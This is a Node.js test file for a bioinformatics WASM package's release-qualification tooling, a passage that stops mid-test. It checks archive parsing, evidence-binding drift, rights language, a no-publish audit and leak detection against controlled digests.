import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import zlib from 'node:zlib';

import { verifyCandidateBinding } from '../scripts/browser-validation-lib.mjs';

import {
  HISTORICAL_CANDIDATE_SHA256,
  INVALID_HISTORICAL_CANDIDATE_SHA256,
  INVALID_HISTORICAL_RECEIPT_SHA256,
  PUBLICATION_STATUS,
  RUNTIME_LIMIT_POLICY,
  QUERY_PREPARATION_POLICY,
  browserCandidateContract,
  browserInstalledInventory,
  decodeUtf8 as decodeDistributionUtf8,
  inspectCandidateTarball,
  portableIdentity,
  verifyFinalCandidateBinding,
} from '../qualification/distribution/binding.mjs';
import {
  auditCandidateLeaks,
  auditGeneratedEvidence,
  auditMetadataAndRights,
  auditNoUpload,
  effectiveCommandArgv,
  matchProhibitedCommandArgv,
} from '../qualification/distribution/audits.mjs';
import {
  assertInstalledTypeConsumerCoverage,
  installedTypeConsumerSource,
  parseBunConsumerLock,
  publicDeclarationExports,
  publicDeclarationValueExports,
  verifyBunConsumerLock,
  verifyInstalledInventory,
  verifyInstalledRuntimeExports,
  verifyNpmConsumerLock,
} from '../qualification/distribution/consumer.mjs';
import {
  buildDistributionReport,
  buildCompletedEvidenceIdentity,
  buildEvidenceInventory,
  buildFinalArtifactManifest,
  buildFreezeRecord,
  buildPostFreezeAttestation,
  buildTerminalEvidenceEnvelope,
  storageFreezePlan,
  distributionSummary,
  makeImmutableTree,
  validateDistributionReport,
  validateCompletedEvidenceIdentity,
  validateDistributionSummary,
  validateEvidenceInventory,
  validateFinalArtifactManifest,
  validateFreezeRecord,
  validatePostFreezeAttestation,
  validateTerminalEvidenceEnvelope,
} from '../qualification/distribution/report.mjs';
import {
  assertBrowserTraceRetention,
  assertExecutedCommandsPlanned,
  closePinnedFiles,
  distributionExecutionContract,
  distributionQualificationOptions,
  markInjectedTestRunner,
  openDistributionExecutables,
  parseSingleJson,
  preparePinnedRuntime,
  runDistributionQualification as qualifyDistribution,
  validateNetworkConfinementEvidence,
  verifyPinnedDistributionExecutables,
  verifyRootImportSideEffects,
} from '../qualification/distribution/qualify.mjs';
import {
  auditNetworkTrace,
  createNetworkTracePrefix,
  networkConfinementCommand,
  openNetworkConfinement,
  removeNetworkTraceFiles,
  retainNetworkTraceFiles,
  runNetworkConfinement,
} from '../qualification/distribution/network-confinement.mjs';
import {
  assertWorkspacePaths,
  checkWorkspacePaths,
  identifyWorkspace,
  isOutsidePath,
  recheckWorkspace,
} from '../qualification/distribution/storage-control.mjs';
import {
  createEvidenceStaging,
  sameFile,
} from '../qualification/controlled-files.mjs';
import { storedCandidatePath } from '../qualification/distribution/stored-candidate.mjs';

const CONTROLLED_ROOT = '/data/tmp/opencode';
const FROZEN_AIRR_FIELDS = Object.freeze([
  'sequence',
  'rev_comp',
  'v_call',
  'd_call',
  'j_call',
  'c_call',
  'v_cigar',
  'd_cigar',
  'j_cigar',
  'c_cigar',
  'sequence_alignment',
  'germline_alignment',
  'cdr1',
  'cdr2',
  'junction',
  'junction_aa',
  'productive',
  'v_identity',
  'j_identity',
  'complete_vdj',
]);
let finalCandidateFixtureOrdinal = 0;

function makeTestTreeWritable(root) {
  for (const entry of fs.readdirSync(root, { withFileTypes: true })) {
    const absolute = path.join(root, entry.name);
    if (entry.isDirectory()) makeTestTreeWritable(absolute);
    else if (entry.isFile()) fs.chmodSync(absolute, 0o600);
  }
  fs.chmodSync(root, 0o700);
}

function removeFinalCandidateFixture(root) {
  if (!fs.existsSync(root)) return;
  makeTestTreeWritable(root);
  fs.rmSync(root, { force: true, recursive: true });
}

function runDistributionQualification(options, dependencies) {
  return qualifyDistribution(options, {
    ...dependencies,
    fixtureClaimRoot: path.join(path.dirname(options.stage_receipt), '.cdr3po-candidate-pack-claims'),
  });
}

test('distribution authoritative UTF-8 decoding is fatal', () => {
  assert.throws(
    () => decodeDistributionUtf8(Buffer.from([0x7b, 0xff, 0x7d]), 'authoritative evidence'),
    /authoritative evidence contains invalid UTF-8/,
  );
});

test('candidate tar inspection rejects malformed UTF-8 headers', () => {
  const header = Buffer.alloc(512);
  header[0] = 0xff;
  header.write('00000000000', 124, 'ascii');
  header.fill(0x20, 148, 156);
  header[156] = '0'.charCodeAt(0);
  writeTarString(header, 257, 6, 'ustar');
  writeTarString(header, 263, 2, '00');
  const checksum = header.reduce((total, byte) => total + byte, 0);
  writeTarOctal(header, 148, 8, checksum);
  const tar = Buffer.concat([header, Buffer.alloc(1024)]);
  assert.throws(
    () => inspectCandidateTarball(zlib.gzipSync(tar)),
    /candidate archive header contains invalid UTF-8/,
  );
});

test('candidate tar inspection caps decompression before archive parsing', () => {
  const oversizedTar = Buffer.alloc(64 * 1024 * 1024 + 1);
  assert.throws(
    () => inspectCandidateTarball(zlib.gzipSync(oversizedTar, { level: 9, mtime: 0 })),
    /candidate gzip could not be decoded/,
  );
});

test('candidate tar inspection requires the same termination and trailing-data checks as sealing', () => {
  const bytes = Buffer.from('software-only fixture\n');
  const entry = Buffer.concat([tarHeader('package/fixture.txt', bytes.length), bytes, Buffer.alloc(padding(bytes.length))]);
  assert.deepEqual(inspectCandidateTarball(zlib.gzipSync(Buffer.concat([entry, Buffer.alloc(1024)]))).paths, ['fixture.txt']);
  assert.throws(() => inspectCandidateTarball(zlib.gzipSync(entry)), /end marker is missing/);
  assert.throws(() => inspectCandidateTarball(zlib.gzipSync(Buffer.concat([entry, Buffer.alloc(1024), Buffer.from('trailing')]))), /trailing data/);
});

test('final-candidate binding accepts exact final #13 evidence and derives browser inputs', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const binding = verifyFinalCandidateBinding(fixture);

    assert.equal(binding.schema, 'cdr3po.final-candidate-binding/1');
    assert.equal(binding.status, 'FINAL_13_QUALIFIED_LOCAL_BYTES_PUBLICATION_BLOCKED');
    assert.deepEqual(binding.workspace, identifyWorkspace(fixture.root));
    assert.equal(binding.candidate.package, '@axonflux/cdr3po-wasm');
    assert.equal(binding.candidate.filename, 'axonflux-cdr3po-wasm-1.4.0.tgz');
    assert.equal(binding.candidate.version, '1.4.0');
    assert.equal(binding.candidate.entryCount, 15);
    assert.equal(binding.policy.queryPreparationPolicy, QUERY_PREPARATION_POLICY);
    assert.equal(binding.policy.runtimeLimitPolicy, RUNTIME_LIMIT_POLICY);
    assert.equal(binding.policy.publicationStatus, PUBLICATION_STATUS);
    assert.equal(binding.evidence.qualificationContract.path, fixture.qualificationContractPath);
    assert.equal(binding.evidence.preparationReceipt.path, fixture.preparationReceiptPath);
    assert.deepEqual(binding.evidence.sourceBuildReceipt, {
      path: fixture.buildReceiptPath,
      ...measurement(fixture.buildReceiptPath),
    });
    assert.equal(binding.lineage.handoff.to_issue, 14);
    assert.deepEqual(
      JSON.parse(fs.readFileSync(fixture.preparationReceiptPath, 'utf8')).tooling,
      {
        builder: JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8')).toolchain.qualification_builder,
        git: JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8')).toolchain.git,
        prepare: JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8')).toolchain.preparation_script,
      },
    );
    const contract = browserCandidateContract(binding);
    const browserBinding = await verifyCandidateBinding({
      candidatePath: fixture.candidatePath,
      receiptPath: fixture.candidateReceiptPath,
      contract,
    });
    assert.deepEqual(contract.source, browserBinding.receipt.source);
    assert.deepEqual(browserInstalledInventory(binding).paths, binding.inventory.paths);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding rejects a preparation Git digest that differs from the sealed source proof', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const contract = JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8'));
    const preparation = JSON.parse(fs.readFileSync(fixture.preparationReceiptPath, 'utf8'));
    const wrongDigest = sha256Bytes(Buffer.from('different Git executable'));
    contract.toolchain.git.sha256 = wrongDigest;
    preparation.tooling.git.sha256 = wrongDigest;
    writeCanonicalJson(fixture.qualificationContractPath, contract);
    writeCanonicalJson(fixture.preparationReceiptPath, preparation);
    refreshBindingInputIdentities(fixture);
    assert.throws(() => verifyFinalCandidateBinding(fixture), /candidate receipt source attestation drift/);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding requires exact preparation receipt and qualification contract paths', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const { preparationReceiptPath, ...missingPreparation } = fixture;
    assert.throws(
      () => verifyFinalCandidateBinding(missingPreparation),
      /preparation receipt path is required/,
    );
    const { qualificationContractPath, ...missingContract } = fixture;
    assert.throws(
      () => verifyFinalCandidateBinding(missingContract),
      /qualification contract path is required/,
    );

    const other = createFinalCandidateFixture();
    try {
      const otherPreparation = path.join(fixture.root, 'other-preparation.json');
      const otherContract = path.join(fixture.root, 'other-contract.json');
      fs.copyFileSync(other.preparationReceiptPath, otherPreparation);
      fs.copyFileSync(other.qualificationContractPath, otherContract);
      assert.throws(
        () => verifyFinalCandidateBinding({
          ...fixture,
          preparationReceiptPath: otherPreparation,
        }),
        /qualification-contract binding drift/,
      );
      assert.throws(
        () => verifyFinalCandidateBinding({
          ...fixture,
          qualificationContractPath: otherContract,
        }),
        /qualification contract candidate path drift/,
      );
    } finally {
      removeFinalCandidateFixture(other.root);
    }
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding checks the workspace identity in each #13 handoff document', () => {
  for (const [key, label] of [
    ['qualificationContractPath', 'qualification contract'],
    ['preparationReceiptPath', 'preparation receipt'],
    ['qualificationReportPath', 'qualification report'],
  ]) {
    const fixture = createFinalCandidateFixture();
    try {
      const file = fixture[key];
      const document = JSON.parse(fs.readFileSync(file, 'utf8'));
      const identity = document.storage.workspace.rootIdentity;
      identity.inode = String(BigInt(identity.inode) + 1n);
      writeCanonicalJson(file, document);
      refreshBindingInputIdentities(fixture);
      assert.throws(() => verifyFinalCandidateBinding(fixture), new RegExp(`${label} workspace binding drift`));
    } finally {
      removeFinalCandidateFixture(fixture.root);
    }
  }
});

test('final-candidate binding rejects a self-consistent source build for different WASM bytes', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const preparation = JSON.parse(fs.readFileSync(fixture.preparationReceiptPath, 'utf8'));
    const contract = JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8'));
    const build = JSON.parse(fs.readFileSync(fixture.buildReceiptPath, 'utf8'));
    fs.writeFileSync(preparation.build.wasm.path, 'different fixture WASM bytes\n');
    build.artifacts.wasm = measurement(preparation.build.wasm.path);
    writeCanonicalJson(fixture.buildReceiptPath, build);
    Object.assign(preparation.build.wasm, build.artifacts.wasm);
    Object.assign(
      contract.surfaces['direct-annotator'].inputs.find(({ role }) => role === 'rebuilt-wasm'),
      build.artifacts.wasm,
    );
    Object.assign(contract.build_receipt, measurement(fixture.buildReceiptPath));
    preparation.build_receipt = contract.build_receipt;
    writeCanonicalJson(fixture.preparationReceiptPath, preparation);
    writeCanonicalJson(fixture.qualificationContractPath, contract);
    const report = JSON.parse(fs.readFileSync(fixture.qualificationReportPath, 'utf8'));
    report.build_receipt = contract.build_receipt;
    writeCanonicalJson(fixture.qualificationReportPath, report);
    refreshBindingInputIdentities(fixture);

    assert.throws(
      () => verifyFinalCandidateBinding(fixture),
      /packed WASM does not match the exact candidate-source WASM build/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding rejects an unpinned WASM build command even when all receipt hashes agree', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const build = JSON.parse(fs.readFileSync(fixture.buildReceiptPath, 'utf8'));
    build.commands[1].argv.pop(); // Remove Cargo's --offline, keeping the Pixi wrapper's flag.
    writeCanonicalJson(fixture.buildReceiptPath, build);
    const preparation = JSON.parse(fs.readFileSync(fixture.preparationReceiptPath, 'utf8'));
    const contract = JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8'));
    const report = JSON.parse(fs.readFileSync(fixture.qualificationReportPath, 'utf8'));
    for (const [file, value] of [
      [fixture.qualificationContractPath, contract],
      [fixture.preparationReceiptPath, preparation],
      [fixture.qualificationReportPath, report],
    ]) {
      Object.assign(value.build_receipt, measurement(fixture.buildReceiptPath));
      writeCanonicalJson(file, value);
    }
    refreshBindingInputIdentities(fixture);

    assert.throws(() => verifyFinalCandidateBinding(fixture), /source build receipt WASM command drift/);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding accepts measured build tools from a relocated Pixi environment', () => {
  const fixture = createFinalCandidateFixture({ relocatedPixi: true });
  try {
    const binding = verifyFinalCandidateBinding(fixture);
    assert.equal(binding.evidence.sourceBuildReceipt.sha256, measurement(fixture.buildReceiptPath).sha256);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding rejects mutated, stale-source, and self-consistent wrong lineage', () => {
  const mutated = createFinalCandidateFixture();
  try {
    const preparation = JSON.parse(fs.readFileSync(mutated.preparationReceiptPath, 'utf8'));
    preparation.candidate.artifact.sha256 = '0'.repeat(64);
    writeCanonicalJson(mutated.preparationReceiptPath, preparation);
    assert.throws(() => verifyFinalCandidateBinding(mutated), /preparation receipt artifact drift/);
  } finally {
    removeFinalCandidateFixture(mutated.root);
  }

  const stale = createFinalCandidateFixture();
  try {
    const contract = JSON.parse(fs.readFileSync(stale.qualificationContractPath, 'utf8'));
    contract.source_reconciliation.qualification_relevant_drift = ['src/runtime.rs'];
    contract.lineage.source_binding.qualification_relevant_drift = 1;
    writeCanonicalJson(stale.qualificationContractPath, contract);
    const preparation = JSON.parse(fs.readFileSync(stale.preparationReceiptPath, 'utf8'));
    preparation.contract = { path: stale.qualificationContractPath, ...measurement(stale.qualificationContractPath) };
    preparation.source_reconciliation = contract.source_reconciliation;
    preparation.lineage = contract.lineage;
    writeCanonicalJson(stale.preparationReceiptPath, preparation);
    const report = JSON.parse(fs.readFileSync(stale.qualificationReportPath, 'utf8'));
    report.contract = measurement(stale.qualificationContractPath);
    report.preparation_receipt = measurement(stale.preparationReceiptPath);
    report.lineage = contract.lineage;
    writeCanonicalJson(stale.qualificationReportPath, report);
    assert.throws(() => verifyFinalCandidateBinding(stale), /qualified source drift is nonempty/);
  } finally {
    removeFinalCandidateFixture(stale.root);
  }

  const wrong = createFinalCandidateFixture();
  try {
    const contract = JSON.parse(fs.readFileSync(wrong.qualificationContractPath, 'utf8'));
    contract.lineage.accepted_sources.runtime_limits.commit = '1'.repeat(40);
    writeCanonicalJson(wrong.qualificationContractPath, contract);
    const preparation = JSON.parse(fs.readFileSync(wrong.preparationReceiptPath, 'utf8'));
    preparation.contract = { path: wrong.qualificationContractPath, ...measurement(wrong.qualificationContractPath) };
    preparation.lineage = contract.lineage;
    writeCanonicalJson(wrong.preparationReceiptPath, preparation);
    const report = JSON.parse(fs.readFileSync(wrong.qualificationReportPath, 'utf8'));
    report.contract = measurement(wrong.qualificationContractPath);
    report.preparation_receipt = measurement(wrong.preparationReceiptPath);
    report.lineage = contract.lineage;
    writeCanonicalJson(wrong.qualificationReportPath, report);
    assert.throws(
      () => verifyFinalCandidateBinding(wrong),
      /accepted runtime-limits lineage commit drift/,
    );
  } finally {
    removeFinalCandidateFixture(wrong.root);
  }
});

test('final-candidate binding rejects historical and synthetic evidence fail-closed', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const report = JSON.parse(fs.readFileSync(fixture.qualificationReportPath, 'utf8'));
    report.fixture = true;
    writeCanonicalJson(fixture.qualificationReportPath, report);
    assert.throws(() => verifyFinalCandidateBinding(fixture), /synthetic qualification report is forbidden/);

    const receipt = JSON.parse(fs.readFileSync(fixture.candidateReceiptPath, 'utf8'));
    receipt.artifact.sha256 = HISTORICAL_CANDIDATE_SHA256;
    writeCanonicalJson(fixture.candidateReceiptPath, receipt);
    assert.throws(() => verifyFinalCandidateBinding(fixture), /candidate SHA-256 drift/);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding explicitly rejects every superseded candidate and receipt identity', () => {
  const fixture = createFinalCandidateFixture();
  try {
    for (const digest of [HISTORICAL_CANDIDATE_SHA256, INVALID_HISTORICAL_CANDIDATE_SHA256]) {
      const receipt = JSON.parse(fs.readFileSync(fixture.candidateReceiptPath, 'utf8'));
      receipt.artifact.sha256 = digest;
      writeCanonicalJson(fixture.candidateReceiptPath, receipt);
      assert.throws(() => verifyFinalCandidateBinding(fixture), /candidate SHA-256 drift/);
    }
    for (const digest of [INVALID_HISTORICAL_RECEIPT_SHA256]) {
      const receipt = JSON.parse(fs.readFileSync(fixture.candidateReceiptPath, 'utf8'));
      receipt.invalidHistoricalReceiptPadding = digest;
      writeCanonicalJson(fixture.candidateReceiptPath, receipt);
      assert.notEqual(measurement(fixture.candidateReceiptPath).sha256, digest);
    }
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding rejects raw actual-pack and report provenance drift', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const pack = JSON.parse(fs.readFileSync(fixture.actualPackJsonPath, 'utf8'));
    pack[0].files[0].size += 1;
    writeCanonicalJson(fixture.actualPackJsonPath, pack);
    const receipt = JSON.parse(fs.readFileSync(fixture.candidateReceiptPath, 'utf8'));
    receipt.pack.actualPackJsonSha256 = measurement(fixture.actualPackJsonPath).sha256;
    receipt.pack.rawStdout = measurement(fixture.actualPackJsonPath);
    writeCanonicalJson(fixture.candidateReceiptPath, receipt);
    refreshBindingInputIdentities(fixture);
    assert.throws(() => verifyFinalCandidateBinding(fixture), /raw actual npm pack size drift/);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }

  const reportFixture = createFinalCandidateFixture();
  try {
    const report = JSON.parse(fs.readFileSync(reportFixture.qualificationReportPath, 'utf8'));
    report.source.tree = 'b'.repeat(40);
    writeCanonicalJson(reportFixture.qualificationReportPath, report);
    assert.throws(() => verifyFinalCandidateBinding(reportFixture), /qualification source drift/);
  } finally {
    removeFinalCandidateFixture(reportFixture.root);
  }
});

test('final-candidate handoff rejects a writable pack receipt or raw stdout before interpreting it', () => {
  const fixture = createFinalCandidateFixture();
  try {
    fs.chmodSync(fixture.candidateReceiptPath, 0o600);
    assert.throws(() => verifyFinalCandidateBinding(fixture), /candidate receipt mode drift/);
    fs.chmodSync(fixture.candidateReceiptPath, 0o444);
    fs.chmodSync(fixture.actualPackJsonPath, 0o600);
    assert.throws(() => verifyFinalCandidateBinding(fixture), /raw actual npm pack JSON mode drift/);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding requires the current record, provenance and query checks from #13', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const report = JSON.parse(fs.readFileSync(fixture.qualificationReportPath, 'utf8'));
    for (const mutation of [
      { record_schema: 'cdr3po.annotation/2' },
      { provenance_schema: 'cdr3po.annotation-provenance/1' },
      { query_fields_checked: ['organism'] },
      { query_fields_checked: ['organism', 'locus'] },
      { query_fields_checked: undefined },
      { qualification: { status: 'qualified' } },
    ]) {
      const drift = structuredClone(report);
      Object.assign(drift.contract_validation, mutation);
      writeCanonicalJson(fixture.qualificationReportPath, drift);
      writeFixtureQualificationSummary(fixture, drift);
      assert.throws(() => verifyFinalCandidateBinding(fixture), /annotation contract drift/);
    }
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final-candidate binding requires 90,240 frozen-field comparisons and bound mutation evidence', () => {
  const missingComparisons = createFinalCandidateFixture();
  try {
    const report = JSON.parse(fs.readFileSync(missingComparisons.qualificationReportPath, 'utf8'));
    delete report.totals.field_comparisons;
    writeCanonicalJson(missingComparisons.qualificationReportPath, report);
    writeFixtureQualificationSummary(missingComparisons, report);
    assert.throws(
      () => verifyFinalCandidateBinding(missingComparisons),
      /qualification field-comparison count drift/,
    );
  } finally {
    removeFinalCandidateFixture(missingComparisons.root);
  }

  const wrongFields = createFinalCandidateFixture();
  try {
    const report = JSON.parse(fs.readFileSync(wrongFields.qualificationReportPath, 'utf8'));
    report.trust4_oracle_parity.compared_fields = report.trust4_oracle_parity.compared_fields.slice(1);
    writeCanonicalJson(wrongFields.qualificationReportPath, report);
    writeFixtureQualificationSummary(wrongFields, report);
    assert.throws(
      () => verifyFinalCandidateBinding(wrongFields),
      /qualification frozen comparator fields drift/,
    );
  } finally {
    removeFinalCandidateFixture(wrongFields.root);
  }

  const mutatedMatrix = createFinalCandidateFixture();
  try {
    fs.appendFileSync(mutatedMatrix.adapterMutationEvidencePath, 'drift');
    assert.throws(
      () => verifyFinalCandidateBinding(mutatedMatrix),
      /adapter mutation evidence bytes drift/,
    );
  } finally {
    removeFinalCandidateFixture(mutatedMatrix.root);
  }
});

test('rights audit accepts the shipped line-wrapped clauses and rejects a missing disclaimer', () => {
  const documents = Object.fromEntries(['README.md', 'NOTICE', 'LICENSES.md'].map((name) =>
    [name, fs.readFileSync(new URL(`../${name}`, import.meta.url))]));
  const fixture = createFinalCandidateFixture({ documents });
  try {
    const binding = verifyFinalCandidateBinding(fixture);
    const cargoManifestPath = path.resolve('Cargo.toml');
    assert.equal(auditMetadataAndRights(binding, cargoManifestPath).status, 'passed');
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }

  const missing = createFinalCandidateFixture({ documents: { ...documents, 'README.md': 'Research use only.\n' } });
  try {
    const binding = verifyFinalCandidateBinding(missing);
    assert.throws(() => auditMetadataAndRights(binding, path.resolve('Cargo.toml')),
      /README\.md is missing required rights language/u);
  } finally {
    removeFinalCandidateFixture(missing.root);
  }
});

test('distribution audits accept the exact candidate and reject leak, rights, and upload drift', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const binding = verifyFinalCandidateBinding(fixture);
    const cargoManifestPath = path.join(fixture.root, 'Cargo.toml');
    fs.writeFileSync(cargoManifestPath, '[package]\nname = "cdr3po"\nversion = "1.4.0"\n');
    const digestIndexPath = path.join(fixture.root, 'controlled-digests.json');
    writeCanonicalJson(digestIndexPath, {
      entries: [],
      schema: 'cdr3po.controlled-digest-index/1',
    });
    assert.equal(
      auditCandidateLeaks({
        candidatePath: fixture.candidatePath,
        controlledDigestIndexPath: digestIndexPath,
      }).status,
      'passed',
    );
    assert.equal(auditMetadataAndRights(binding, cargoManifestPath).status, 'passed');
    fs.writeFileSync(cargoManifestPath, '[package]\nname = "cdr3po"\nversion = "0.9.0"\n');
    assert.throws(
      () => auditMetadataAndRights(binding, cargoManifestPath),
      /Cargo package version drift/,
    );
    assert.equal(
      auditNoUpload({
        commands: [
          {
            argv: ['npm', 'ci', '--ignore-scripts', '--no-audit', '--no-fund', '--offline'],
            cwd: fixture.root,
            environment: { LC_ALL: 'C', TZ: 'UTC' },
          },
          {
            argv: ['node', 'tests/browser_example_smoke.mjs'],
            bindAddress: '127.0.0.1',
            cwd: fixture.root,
            environment: { LC_ALL: 'C', TZ: 'UTC' },
          },
        ],
        schema: 'cdr3po.distribution-command-manifest/1',
      }, { browserRequests: ['http://127.0.0.1:4173/index.html'] }).status,
      'passed',
    );
    assert.throws(
      () => auditNoUpload({
        commands: [{ argv: ['npm', 'publish'], cwd: fixture.root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
        schema: 'cdr3po.distribution-command-manifest/1',
      }),
      /no-upload audit found 1 violation/,
    );
    for (const argv of [
      ['/pinned/node', '/pinned/lib/node_modules/npm/bin/npm-cli.js', 'publish'],
      ['/pinned/node', '/pinned/lib/node_modules/npm/bin/npm-cli.js', 'stage', 'publish'],
      ['/pinned/node', '/pinned/lib/node_modules/npm/bin/npm-cli.js', 'dist-tag', 'add'],
      ['/pinned/node', '/pinned/lib/node_modules/npm/bin/npm-cli.js', 'pack', '--json'],
      ['/pinned/node', '/pinned/lib/node_modules/npm/bin/npm-cli.js', 'ci', '--ignore-scripts'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: fixture.root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
      );
    }
    assert.equal(
      auditNoUpload({
        commands: [{
          argv: [
            '/pinned/node',
            '/pinned/lib/node_modules/npm/bin/npm-cli.js',
            'ci',
            '--ignore-scripts',
            '--offline',
          ],
          cwd: fixture.root,
          environment: { LC_ALL: 'C', TZ: 'UTC' },
        }],
        schema: 'cdr3po.distribution-command-manifest/1',
      }).status,
      'passed',
    );
    const unsafeConfiguration = path.join(fixture.root, 'unsafe-command.mjs');
    fs.writeFileSync(unsafeConfiguration, 'const command = "npm publish";\n');
    assert.throws(
      () => auditNoUpload({ commands: [], schema: 'cdr3po.distribution-command-manifest/1' }, {
        configurationFiles: [unsafeConfiguration],
      }),
      /no-upload audit found 1 violation/,
    );

    const leakPackage = { ...fixture.packageFiles, 'npm/dist/leak.map': '{"sourcesContent":["secret"]}\n' };
    writeTarGzip(fixture.candidatePath, fixture.packageRoot, Object.keys(leakPackage), leakPackage);
    assert.throws(
      () => auditCandidateLeaks({
        candidatePath: fixture.candidatePath,
        controlledDigestIndexPath: digestIndexPath,
      }),
      /candidate leak audit found/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('candidate leak audit finds controlled chunks at arbitrary byte offsets', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const controlled = Buffer.from('controlled-fragment-for-offset-regression');
    const offset = 3;
    const packageFiles = {
      ...fixture.packageFiles,
      'npm/dist/embedded.bin': Buffer.concat([Buffer.from('abc'), controlled, Buffer.from('tail')]),
    };
    writeTarGzip(fixture.candidatePath, fixture.packageRoot, Object.keys(packageFiles), packageFiles);
    const digestIndexPath = path.join(fixture.root, 'controlled-digests.json');
    writeCanonicalJson(digestIndexPath, {
      entries: [
        {
          approvedPackagePaths: [],
          category: 'controlled-regression-fixture',
          chunkSha256: [{ bytes: controlled.length, sha256: sha256Bytes(controlled) }],
          evidenceId: 'controlled-offset-regression',
          sha256: sha256Bytes(Buffer.from('different-complete-controlled-object')),
        },
      ],
      schema: 'cdr3po.controlled-digest-index/1',
    });
    assert.throws(
      () => auditCandidateLeaks({
        candidatePath: fixture.candidatePath,
        controlledDigestIndexPath: digestIndexPath,
      }),
      /candidate leak audit found 1 prohibited match/,
    );
    assert.notEqual(offset % controlled.length, 0);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('leak audits keep ordered findings for overlapping, repeated, and shared fingerprints', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-leak-order-'));
  try {
    const approved = 'references/human-bcr@1.fa.gz';
    const copy = 'copy.bin';
    const original = '121212!';
    const chunk = (text) => ({ bytes: text.length, sha256: sha256Bytes(text) });
    const reference = {
      evidenceId: 'ref', category: 'references', sha256: sha256Bytes(original), approvedPackagePaths: [approved],
      chunkSha256: ['12!', '121', '121', original].map(chunk),
    };
    const other = {
      evidenceId: 'other', category: 'corpus', sha256: sha256Bytes(original), approvedPackagePaths: [],
      chunkSha256: ['2121', '121'].map(chunk),
    };
    const controlledDigestIndexPath = path.join(root, 'digests.json');
    writeCanonicalJson(controlledDigestIndexPath, { schema: 'cdr3po.controlled-digest-index/1', entries: [reference, other] });
    const candidatePath = path.join(root, 'fixture.tgz');
    const exact = (path, { evidenceId, category }) => ({ path, rule: 'controlled-exact-digest', evidenceId, category });
    const fragment = (path, { evidenceId, category }, offset, bytes) =>
      ({ path, rule: 'controlled-chunk-digest', evidenceId, category, offset, bytes });
    const refChunks = (file) => [fragment(file, reference, 4, 3), fragment(file, reference, 0, 3),
      fragment(file, reference, 0, 3), fragment(file, reference, 0, 7)];
    const otherChunks = (file) => [fragment(file, other, 1, 4), fragment(file, other, 0, 3)];
    const checkPackage = (files, expected) => {
      writeTarGzip(candidatePath, root, Object.keys(files), files);
      assert.throws(() => auditCandidateLeaks({ candidatePath, controlledDigestIndexPath }), (error) => {
        assert.deepEqual(error.actual, expected);
        return true;
      });
    };
    checkPackage({ [approved]: original, [copy]: original }, [
      exact(copy, reference), ...refChunks(copy), exact(copy, other), ...otherChunks(copy),
      exact(approved, other), ...otherChunks(approved),
    ]);
    checkPackage({ [approved]: original + '?' }, [...refChunks(approved), ...otherChunks(approved)]);

    const evidence = path.join(root, 'evidence');
    fs.mkdirSync(path.dirname(path.join(evidence, approved)), { recursive: true });
    fs.writeFileSync(path.join(evidence, approved), original);
    fs.writeFileSync(path.join(evidence, copy), original);
    assert.throws(() => auditGeneratedEvidence({ root: evidence, controlledDigestIndexPath }),
      /generated evidence leak audit found 16 prohibited match\(es\)/u);
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('generated evidence leak audit scans produced artifacts against controlled digests', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-generated-evidence-'));
  try {
    const controlled = Buffer.from('controlled-generated-evidence-fragment');
    const digestIndexPath = path.join(root, 'controlled-digests.json');
    const evidenceRoot = path.join(root, 'evidence');
    fs.mkdirSync(evidenceRoot);
    writeCanonicalJson(digestIndexPath, {
      entries: [
        {
          approvedPackagePaths: [],
          category: 'controlled-regression-fixture',
          chunkSha256: [{ bytes: controlled.length, sha256: sha256Bytes(controlled) }],
          evidenceId: 'controlled-generated-evidence-regression',
          sha256: sha256Bytes(Buffer.from('different-controlled-object')),
        },
      ],
      schema: 'cdr3po.controlled-digest-index/1',
    });
    fs.writeFileSync(path.join(evidenceRoot, 'safe.json'), canonicalJson({ status: 'passed' }));
    assert.equal(
      auditGeneratedEvidence({ root: evidenceRoot, controlledDigestIndexPath: digestIndexPath }).status,
      'passed',
    );
    const excludedLeak = path.join(evidenceRoot, 'excluded-leak.bin');
    fs.writeFileSync(
      excludedLeak,
